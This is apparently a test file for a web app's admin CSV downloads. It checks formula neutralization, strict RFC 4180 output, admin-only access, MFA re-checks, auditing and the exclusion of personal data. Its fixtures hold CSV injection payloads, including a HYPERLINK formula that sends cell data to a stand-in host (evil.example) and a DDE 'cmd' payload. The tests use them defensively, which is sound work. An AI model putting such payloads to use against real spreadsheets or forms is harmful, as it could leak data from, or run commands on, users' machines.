// CSV downloads (§9.4 "Export CSV", §21.1 #4 and #9; brief 2.9 moved them to Data →
// Download a spreadsheet): the writer (RFC 4180, UTF-8 with a BOM, formulas neutralized,
// streamed from a cursor), and the four downloads at /admin/data/download/:kind: admin
// only, MFA re-checked after 15 minutes, inquiries and field entries limited to the
// Data page's period, nothing staff-only about places or people in any file, and
// audited (crm.export_csv for inquiries and contacts, data.export_csv for the others)
// with the period and the row count before the first byte.

// Why formulas matter: a CSV opened in Excel or Google Sheets runs any cell that starts
// with =, +, - or @ as a formula. A visitor who types =HYPERLINK(...) into the contact
// form could then leak data or run commands on a staff laptop (CSV injection). The
// writer puts an apostrophe in front of such cells, including after a ; or a line
// break, where a spreadsheet set to split on ; starts a new cell.
//
// Set-up: one database (plain seed). Unlike most files, the fixtures are built at
// module load with top-level await (the inquiries with formula-shaped answers, a
// project with field entries, a staff reply) and shared by every test. Downloads are
// POSTs with the CSRF header, read back as raw bytes and parsed with the strict
// RFC 4180 reader below, so a malformed file fails even where a lenient parser would
// cope. Nothing leaves the machine.
import { test, describe, before } from 'node:test';
import assert from 'node:assert/strict';
import { createTestApp } from '../helpers/app.js';
import { signedInCookie } from '../helpers/auth.js';

const { request, db } = await createTestApp();
const csv = await import('../../src/services/csv.js');
const crm = await import('../../src/services/crm.js');
const { spamReasonText } = await import('../../src/services/spam.js');

// ---------------------------------------------------------------------------------
// Helpers

/** A strict RFC 4180 reader: CRLF rows, quoted fields, and no stray line breaks. */
// Strict on purpose: it refuses a bare line break or a stray quote outside a quoted
// field, the two mistakes that would shift every later column in a spreadsheet.
function parseCsv(text) {
  const rows = [];
  let row = [];
  let cell = '';
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quoted) {
      if (ch === '"' && text[i + 1] === '"') {
        cell += '"';
        i += 1;
      } else if (ch === '"') {
        quoted = false;
      } else {
        cell += ch;
      }
    } else if (ch === '"' && cell === '') {
      quoted = true;
    } else if (ch === ',') {
      row.push(cell);
      cell = '';
    } else if (ch === '\r' && text[i + 1] === '\n') {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = '';
      i += 1;
    } else {
      assert.ok(ch !== '\r' && ch !== '\n', `a line break outside quotes at character ${i}`);
      assert.ok(ch !== '"', `a quote inside an unquoted field at character ${i}`);
      cell += ch;
    }
  }
  assert.equal(quoted, false, 'every quoted field is closed');
  assert.equal(cell, '', 'the file ends with CRLF');
  assert.equal(row.length, 0, 'the file ends with CRLF');
  return rows;
}

/** A download as raw bytes, the BOM checked, then as objects keyed by the headings. */
function readFile(res) {
  const bytes = res.body;
  assert.ok(Buffer.isBuffer(bytes), 'the response body was kept as bytes');
  assert.deepEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf], 'starts with the UTF-8 BOM');
  const [header, ...rows] = parseCsv(bytes.toString('utf8').slice(1));
  for (const r of rows) assert.equal(r.length, header.length, 'every row has a cell per heading');
  return { header, rows: rows.map((r) => Object.fromEntries(header.map((h, i) => [h, r[i]]))) };
}

// A supertest parser that keeps the body as a Buffer, so the BOM bytes can be checked.
const bytes = (res, cb) => {
  const chunks = [];
  res.on('data', (c) => chunks.push(c));
  res.on('end', () => cb(null, Buffer.concat(chunks)));
};

/** A signed-in admin-site session and its CSRF token. */
async function session(roles) {
  const { id, cookie } = await signedInCookie(roles);
  const res = await request.get('/api/auth/session').set('Cookie', cookie).expect(200);
  return { id, cookie, csrf: res.body.csrfToken };
}

/** Make the session's last MFA check older than 15 minutes. */
async function staleMfa(userId) {
  await db.raw(`update "session" set sess = jsonb_set(sess::jsonb, '{mfaAt}', '0')::json where sess ->> 'userId' = ?`, [String(userId)]);
}

// Downloads are POSTs (with the CSRF token) so a link or image on another site can never
// start one; the GET of the same address is the confirmation page.
function download(who, path) {
  return request.post(path).set('Cookie', who.cookie).set('X-CSRF-Token', who.csrf).buffer(true).parse(bytes);
}

async function exportAudits(action = 'crm.export_csv') {
  return db('audit_log').where({ action }).orderBy('id');
}

let seq = 0;
/** One inquiry through the real intake (services/crm.js), as the public form sends it. */
async function inquiry(fields) {
  seq += 1;
  return crm.receiveInquiry({
    type: 'other',
    name: `Person ${seq}`,
    email: `csv-${process.pid}-${seq}@example.org`,
    countryCode: 'US',
    pillarKeys: ['education'],
    supportKeys: ['funding'],
    message: `Message number ${seq}`,
    consent: true,
    sourcePage: '/contact',
    ...fields,
  });
}

// ---------------------------------------------------------------------------------
// The data: formula-shaped answers in every kind of field, two statuses, one inquiry
// long past the response limit, and suspected spam.

const formulaDonor = await inquiry({
  type: 'donor',
  name: '=HYPERLINK("https://evil.example/?"&A2,"Click")',
  phone: '+677 7412345',
  message: '\t=cmd|\' /C calc\'!A0',
  pillarKeys: ['education'],
});
const formulaBusiness = await inquiry({
  type: 'business',
  name: '@SUM(1+1)',
  organization: '+SUM(1,2)',
  role: '-Owner',
  message: '\r=1+1\r\nsecond line, with a comma and "quotes"',
  pillarKeys: ['jobs'],
});
// No comma or quote, so RFC 4180 would not quote it: the ";" is what a spreadsheet set
// to ";" would split at.
const contacted = await inquiry({ type: 'funder', name: 'Contacted Funder', organization: 'Water Trust Test;=HYPERLINK(CHAR(104)&B2)', role: 'Director', message: 'We fund water projects.\n-Rain tanks;@SUM(1)', pillarKeys: ['basic_needs'] });
await db('crm_records').where({ id: contacted.recordId }).update({ status: 'contacted' });
// Six weeks old and never answered: past 5 business days whatever the holidays.
await db('inquiries').where({ id: formulaDonor.inquiryId }).update({ submitted_at: db.raw(`now() - interval '42 days'`) });
const spam = await crm.receiveInquiry(
  { type: 'other', name: 'Spam Bot', email: `spam-${process.pid}@example.org`, countryCode: 'US', pillarKeys: ['education'], supportKeys: ['funding'], message: 'Buy now', consent: true, sourcePage: '/contact' },
  { spamReason: 'honeypot' },
);
assert.equal(spam.status, 'spam');

const admin = await session(['admin']);

// ---------------------------------------------------------------------------------

// ---------------------------------------------------------------------------------
// Field entries and projects for the Data files

async function fixtures() {
  const [type] = await db('project_types').orderBy('id').limit(1).select('id');
  const focus = await db('focus_areas').orderBy('id').first('id');
  const province = await db('provinces').orderBy('id').first('id');
  const [project] = await db('projects')
    .insert({ slug: 'csv-water', name: 'Csv Water', project_type_id: type.id, focus_area_id: focus.id, province_id: province.id, area_label: 'Auki area', status: 'active', start_date: '2026-01-05', is_published: true })
    .returning('id');
  const field = await signedInCookie(['field']);
  const reviewer = await signedInCookie(['admin']);
  const [metric] = await db('metric_definitions').insert({ key: 'csv_people_served', unit: 'people', value_type: 'integer', aggregation: 'sum', period: 'all_time', is_public: false }).returning('id');
  const [v] = await db('metric_definition_versions').insert({ metric_definition_id: metric.id, version_no: 1, label: 'People served', definition_text: 'People.', dedupe_rule_text: 'Once.' }).returning('id');
  await db('metric_definitions').where({ id: metric.id }).update({ published_version_id: v.id, draft_version_id: v.id });
  const today = (await crm.crmClock()).today; // the staff day, as the Data period counts
  const entry = (status, entryType = 'people_served', extra = {}) => ({
    project_id: project.id,
    entry_type: entryType,
    submitted_by: field.id,
    device_created_at: new Date(),
    visit_date: today,
    gps_status: 'captured',
    gps_lat: -8.7712,
    gps_lon: 160.7034,
    gps_accuracy_m: 5,
    status,
    reviewed_by: status === 'pending_review' ? null : reviewer.id,
    reviewed_at: status === 'pending_review' ? null : new Date(),
    review_comment: status === 'needs_changes' ? 'Please add the count.' : null,
    client_app_version: 'test',
    note: entryType === 'story' ? 'A story about Mary.' : '=1+1 note',
    ...extra,
  });
  const [approved] = await db('field_reports').insert(entry('approved')).returning('id');
  await db('field_reports').insert([entry('approved', 'story'), entry('pending_review')]);
  await db('field_metric_values').insert({ report_id: approved.id, metric_definition_id: metric.id, value: 42 });
  return { projectId: project.id, approvedId: approved.id, today };
}
const fx = await fixtures();

// A staff reply to the contacted funder's inquiry.
await db('crm_notes').insert({ record_id: contacted.recordId, inquiry_id: contacted.inquiryId, kind: 'email_out', body: 'Thank you, we will be in touch.' });

// The writer on its own: formula neutralising, RFC 4180 quoting with CRLF line ends,
// streaming in chunks from a database cursor (so a large export never sits in memory),
// and file names built from fixed parts only (no header injection).
describe('the CSV writer (services/csv.js)', () => {
  test('cells that start like a formula get a leading apostrophe (=, +, -, @, tab, CR)', () => {
    for (const trigger of ['=', '+', '-', '@', '\t', '\r']) {
      assert.equal(csv.neutralizeFormula(`${trigger}1+1`), `'${trigger}1+1`, JSON.stringify(trigger));
    }
    for (const safe of ['', 'Hello', ' =1', "'=1", 'a=b', '1-2', 'x@y.org']) assert.equal(csv.neutralizeFormula(safe), safe, JSON.stringify(safe));
    // Numbers the app computed are not text a visitor typed.
    assert.equal(csv.csvCell(-5), '-5');
    assert.equal(csv.csvCell('-5'), "'-5");
  });

  test('RFC 4180 quoting, CRLF line ends, empty nulls and Yes/No', () => {
    assert.equal(csv.csvRow(['a', 'b,c', 'say "hi"', 'two\nlines', null, undefined, true, false, 12]), 'a,"b,c","say ""hi""","two\nlines",,,Yes,No,12\r\n');
    // Neutralized first, then quoted: the apostrophe sits inside the quotes.
    assert.equal(csv.csvCell('=A1,B1'), `"'=A1,B1"`);
    assert.equal(csv.csvCell('\r=1'), `"'\r'=1"`);
  });

  test('a formula after a semicolon or a line break gets an apostrophe too (a ";" spreadsheet starts a cell there)', () => {
    // Excel set to ";" splits each line at every ";", and honours a quote only at the
    // start of a piece, so quoting the field would not keep this in one cell.
    assert.equal(csv.csvCell('a;=1+1'), "a;'=1+1");
    assert.equal(csv.csvRow([12, 'Jane;=HYPERLINK(CHAR(104)&B2)', 'plain']), "12,Jane;'=HYPERLINK(CHAR(104)&B2),plain\r\n");
    assert.equal(csv.csvCell('Hello\n-bullet\r\n@x'), `"Hello\n'-bullet\r\n'@x"`);
    assert.equal(csv.csvCell('x;\t=1'), "x;'\t=1");
    // Only where a trigger follows: plain semicolons and line breaks are left alone.
    for (const safe of ['a;b', 'one; two', 'line one\r\nline two', 'a=b;c-d', '1;2']) assert.equal(csv.neutralizeFormula(safe), safe, JSON.stringify(safe));
  });

  test('a whole file: BOM, header, rows, parsed back exactly', async () => {
    const rows = [
      { id: 1, name: 'Mele, "Ana"', note: 'Line one\r\nLine two' },
      { id: 2, name: '=2+3', note: null },
    ];
    const text = await csv.toCsv([{ header: 'Number', key: 'id' }, { header: 'Name', key: 'name' }, { header: 'Note', value: (r) => r.note ?? '' }], rows);
    assert.ok(text.startsWith('﻿Number,Name,Note\r\n'));
    const parsed = parseCsv(text.slice(1));
    assert.deepEqual(parsed, [
      ['Number', 'Name', 'Note'],
      ['1', 'Mele, "Ana"', 'Line one\r\nLine two'],
      ['2', "'=2+3", ''],
    ]);
  });

  test('large files are written in chunks that join into one valid file', async () => {
    const many = Array.from({ length: 3000 }, (_, i) => ({ n: i, text: `row ${i}, with "quotes" and ünïcödé` }));
    const chunks = [];
    for await (const chunk of csv.csvChunks([{ header: 'n', key: 'n' }, { header: 'text', key: 'text' }], many)) chunks.push(chunk);
    assert.ok(chunks.length > 1, `streamed in several chunks (got ${chunks.length})`);
    const parsed = parseCsv(chunks.join('').slice(1));
    assert.equal(parsed.length, 3001);
    assert.deepEqual(parsed[3000], ['2999', 'row 2999, with "quotes" and ünïcödé']);
  });

  test('cursorRows reads a query through a cursor in batches, in order', async () => {
    const got = await db.transaction(async (trx) => {
      const out = [];
      const query = trx.select(trx.raw('g::int as n')).from(trx.raw('generate_series(1, ?) as g', [7])).orderBy('n');
      for await (const row of csv.cursorRows(trx, query, { batchSize: 3 })) out.push(row.n);
      return out;
    });
    assert.deepEqual(got, [1, 2, 3, 4, 5, 6, 7]);
  });

  test('download names are generated, never free text', () => {
    assert.equal(csv.csvFilename('srca-crm', 'records', '2026-12-01'), 'srca-crm-records-2026-12-01.csv');
    assert.throws(() => csv.csvFilename('a"b'));
    assert.throws(() => csv.csvFilename('a\r\nb'));
  });
});

const KINDS = ['inquiries', 'contacts', 'entries', 'projects'];

// Exports carry personal data in bulk, so only admins may download, with the CSRF
// token. A refused attempt writes no audit row. The Object.prototype test guards against
// a lookup on a plain object turning "constructor" into a hang or a 500.
describe('who can download (admin only)', () => {
  for (const roles of [['viewer'], ['editor']]) {
    test(`${roles.join(' + ')}: every download and confirmation page is refused, nothing audited`, async () => {
      const who = await session(roles);
      const before = (await exportAudits()).length + (await exportAudits('data.export_csv')).length;
      for (const kind of KINDS) {
        const res = await download(who, `/admin/data/download/${kind}?range=3m`);
        assert.equal(res.status, 403, kind);
        assert.doesNotMatch(String(res.headers['content-type']), /text\/csv/);
        await request.get(`/admin/data/download/${kind}`).set('Cookie', who.cookie).expect(403);
      }
      assert.equal((await exportAudits()).length + (await exportAudits('data.export_csv')).length, before);
    });
  }

  test('a field-only account is refused', async () => {
    const who = await session(['field']);
    assert.equal((await download(who, '/admin/data/download/inquiries')).status, 403);
  });

  test('visitors are sent to sign in', async () => {
    const res = await request.get('/admin/data/download/inquiries?range=30d').expect(303);
    assert.equal(res.headers.location, `/login?next=${encodeURIComponent('/admin/data/download/inquiries?range=30d')}`);
  });

  test('the download needs the CSRF token', async () => {
    await request.post('/admin/data/download/inquiries').set('Cookie', admin.cookie).expect(403);
  });

  test('an unknown download is a 404', async () => {
    assert.equal((await download(admin, '/admin/data/download/notes')).status, 404);
    await request.get('/admin/data/download/notes').set('Cookie', admin.cookie).expect(404);
  });

  // SC-4: the kind was looked up on a plain object, so Object.prototype's names found a
  // function that never called next (the request hung) or threw (500).
  test('a kind named after an Object.prototype member is a 404, never a hang or a 500', async () => {
    for (const kind of ['constructor', 'toString', '__proto__', 'valueOf', 'hasOwnProperty', 'isPrototypeOf']) {
      const page = await request.get(`/admin/data/download/${kind}`).set('Cookie', admin.cookie).timeout(5000);
      assert.equal(page.status, 404, `GET ${kind}`);
      assert.equal((await download(admin, `/admin/data/download/${kind}`)).status, 404, `POST ${kind}`);
    }
  });
});

// Even an admin must have entered a sign-in code in the last 15 minutes; a stolen but
// idle session cannot export. The redirect brings the person back to where they were.
describe('the MFA re-check (§9.4, §15)', () => {
  test('a stale check sends the download back through /mfa to the page it came from', async () => {
    const who = await session(['admin']);
    await staleMfa(who.id);
    const before = (await exportAudits()).length;
    const res = await request
      .post('/admin/data/download/inquiries?range=3m')
      .set('Cookie', who.cookie)
      .set('X-CSRF-Token', who.csrf)
      .set('Host', '127.0.0.1')
      .set('Referer', 'http://127.0.0.1/admin/data/download/inquiries?range=3m')
      .expect(303);
    assert.equal(res.headers.location, `/mfa?next=${encodeURIComponent('/admin/data/download/inquiries?range=3m')}`);
    assert.equal((await exportAudits()).length, before, 'nothing exported, nothing audited');
  });

  test('a stale check sends the confirmation page through /mfa and back', async () => {
    const who = await session(['admin']);
    await staleMfa(who.id);
    const res = await request.get('/admin/data/download/entries?range=year').set('Cookie', who.cookie).expect(303);
    assert.equal(res.headers.location, `/mfa?next=${encodeURIComponent('/admin/data/download/entries?range=year')}`);
  });
});

// Download one file as the admin and check its headers: CSV type, a generated attachment
// name, and no-store so no cache keeps a copy.
async function file(kind, range = '3m') {
  const res = await download(admin, `/admin/data/download/${kind}?range=${range}`);
  assert.equal(res.status, 200, `${kind}: ${res.status}`);
  assert.match(res.headers['content-type'], /^text\/csv; charset=utf-8/);
  assert.match(res.headers['content-disposition'], new RegExp(`^attachment; filename="srca-${kind}-[a-z0-9-]*\\d{4}-\\d{2}-\\d{2}\\.csv"$`));
  assert.match(res.headers['cache-control'], /no-store/);
  return readFile(res);
}

// The inquiries file: the chosen period decides what is in it, suspected spam never is,
// the client's hashed address is never a column, and typed formulas come out inert.
describe('inquiries', () => {
  test('the period decides which messages are in it; suspected spam never is', async () => {
    const three = await file('inquiries', '3m');
    const ids = three.rows.map((r) => Number(r['Inquiry number']));
    for (const i of [formulaDonor, formulaBusiness, contacted]) assert.ok(ids.includes(i.inquiryId), `inquiry ${i.inquiryId} in the 3-month file`);
    assert.ok(!ids.includes(spam.inquiryId), 'no suspected spam');
    const thirty = await file('inquiries', '30d');
    const ids30 = thirty.rows.map((r) => Number(r['Inquiry number']));
    assert.ok(!ids30.includes(formulaDonor.inquiryId), 'the 42-day-old message is outside the last 30 days');
    assert.ok(ids30.includes(contacted.inquiryId));
  });

  test('columns: replies and contact status in, IP and spam out; formulas neutralized; the reply limit', async () => {
    const { header, rows } = await file('inquiries', '3m');
    assert.ok(header.includes('Staff replies'));
    assert.ok(header.includes('Contact status'));
    for (const h of header) assert.doesNotMatch(h, /ip|spam|hash/i, h);
    const byId = Object.fromEntries(rows.map((r) => [Number(r['Inquiry number']), r]));
    assert.equal(byId[contacted.inquiryId]['Staff replies'], 'Thank you, we will be in touch.');
    assert.equal(byId[contacted.inquiryId]['Contact status'], 'Contacted');
    assert.equal(byId[formulaDonor.inquiryId].From, `'=HYPERLINK("https://evil.example/?"&A2,"Click")`);
    assert.equal(byId[formulaDonor.inquiryId]['Waiting too long for a reply'], 'Yes');
    assert.equal(byId[formulaBusiness.inquiryId]['Waiting too long for a reply'], 'No');
  });

  test('audited as crm.export_csv with the period and the row count', async () => {
    const before = (await exportAudits()).length;
    const { rows } = await file('inquiries', '3m');
    const audits = await exportAudits();
    assert.equal(audits.length, before + 1);
    const last = audits.at(-1);
    assert.equal(last.entity_type, 'crm_export');
    assert.equal(last.entity_id, 'inquiries');
    assert.deepEqual(last.after, { export: 'inquiries', range: '3m', rowCount: rows.length });
  });
});

describe('contacts', () => {
  test('one row per contact, the main email first; audited as crm.export_csv', async () => {
    // A contact staff added by hand, with no message yet: it is a real contact.
    const [byHand] = await db('crm_records').insert({ display_name: 'Added By Hand', record_kind: 'organization', relationship_type: 'donor', country_code: 'US', created_at: db.raw("now() - interval '1 day'") }).returning('id');
    const { header, rows } = await file('contacts');
    const records = await db('crm_records').count({ n: '*' }).first();
    assert.equal(rows.length, Number(records.n) - 1, 'every contact but the one only spam made');
    assert.ok(!rows.some((r) => Number(r['Contact number']) === spam.recordId), 'a contact only suspected spam made is left out');
    assert.ok(!rows.some((r) => /Spam Bot|spam-/.test(`${r.Name} ${r['Main email']}`)));
    assert.ok(rows.some((r) => Number(r['Contact number']) === byHand.id), 'a contact added by hand stays');
    assert.ok(header.includes('Main email') && header.includes('Other emails'));
    const funder = rows.find((r) => Number(r['Contact number']) === contacted.recordId);
    assert.match(funder['Main email'], /@example\.org$/);
    assert.equal(funder.Status, 'Contacted');
    assert.deepEqual((await exportAudits()).at(-1).after, { export: 'contacts', range: 'all', rowCount: rows.length });
  });
});

// Approved entries only, never stories (they are about people), and no GPS, review
// comments or anything else that could place or name a beneficiary.
describe('field entries', () => {
  test('approved entries only, no stories, one column per indicator, nothing about places or people', async () => {
    const { header, rows } = await file('entries', '30d');
    assert.equal(rows.length, 1);
    assert.equal(rows[0]['Entry number'], fx.approvedId);
    assert.equal(rows[0]['People served (people)'], '42');
    assert.equal(rows[0].Notes, "'=1+1 note");
    for (const h of header) assert.doesNotMatch(h, /gps|latitude|longitude|about|comment/i, h);
    assert.doesNotMatch(rows.map((r) => Object.values(r).join(',')).join('\n'), /-8\.77|160\.70|Mary/);
    const last = (await exportAudits('data.export_csv')).at(-1);
    assert.equal(last.entity_type, 'data_export');
    assert.deepEqual(last.after, { export: 'entries', range: '30d', rowCount: 1 });
  });
});

// Every live project (the export reads liveProjectSql, so drafts and Recently deleted
// are left out) with its progress, but only the public place label, never the exact spot.
describe('projects', () => {
  test('every project with its progress and results, and never an exact place', async () => {
    const { header, rows } = await file('projects');
    const all = await db('projects').count({ n: '*' }).first();
    assert.equal(rows.length, Number(all.n));
    for (const h of header) assert.doesNotMatch(h, /address|exact|latitude|longitude|gps/i, h);
    const p = rows.find((r) => Number(r['Project number']) === fx.projectId);
    assert.equal(p.Place, 'Auki area');
    assert.equal(p['Approved entries'], '2');
    assert.equal(p['Entries waiting for review'], '1');
    assert.equal(p['People served (people)'], '42');
    assert.match(p.Progress, /^Ongoing since 2026$|of/);
    assert.deepEqual((await exportAudits('data.export_csv')).at(-1).after, { export: 'projects', range: 'all', rowCount: rows.length });
  });
});

describe('the confirmation page', () => {
  test('says how many rows, which period, and posts back with the period', async () => {
    const res = await request.get('/admin/data/download/inquiries?range=3m').set('Cookie', admin.cookie).expect(200);
    assert.match(res.text, /The file will have \d+ inquir(y|ies)\./);
    assert.match(res.text, /received in the last 3 months/);
    assert.match(res.text, /action="\/admin\/data\/download\/inquiries\?range=3m"/);
    assert.match(res.text, /Suspected spam is left out/);
    assert.match(res.text, /href="\/admin\/data\?range=3m#downloads"/);
    assert.doesNotMatch(res.text, /\sstyle=/);
  });

  test('an empty file says it will only have column headings', async () => {
    await db('field_reports').where({ id: fx.approvedId }).update({ visit_date: '2020-01-01' });
    try {
      const res = await request.get('/admin/data/download/entries?range=30d').set('Cookie', admin.cookie).expect(200);
      assert.match(res.text, /only have column headings/);
    } finally {
      await db('field_reports').where({ id: fx.approvedId }).update({ visit_date: fx.today });
    }
  });

  test('a bad period is the default (last 3 months)', async () => {
    const res = await request.get('/admin/data/download/inquiries?range=forever').set('Cookie', admin.cookie).expect(200);
    assert.match(res.text, /\?range=3m"/);
  });
});
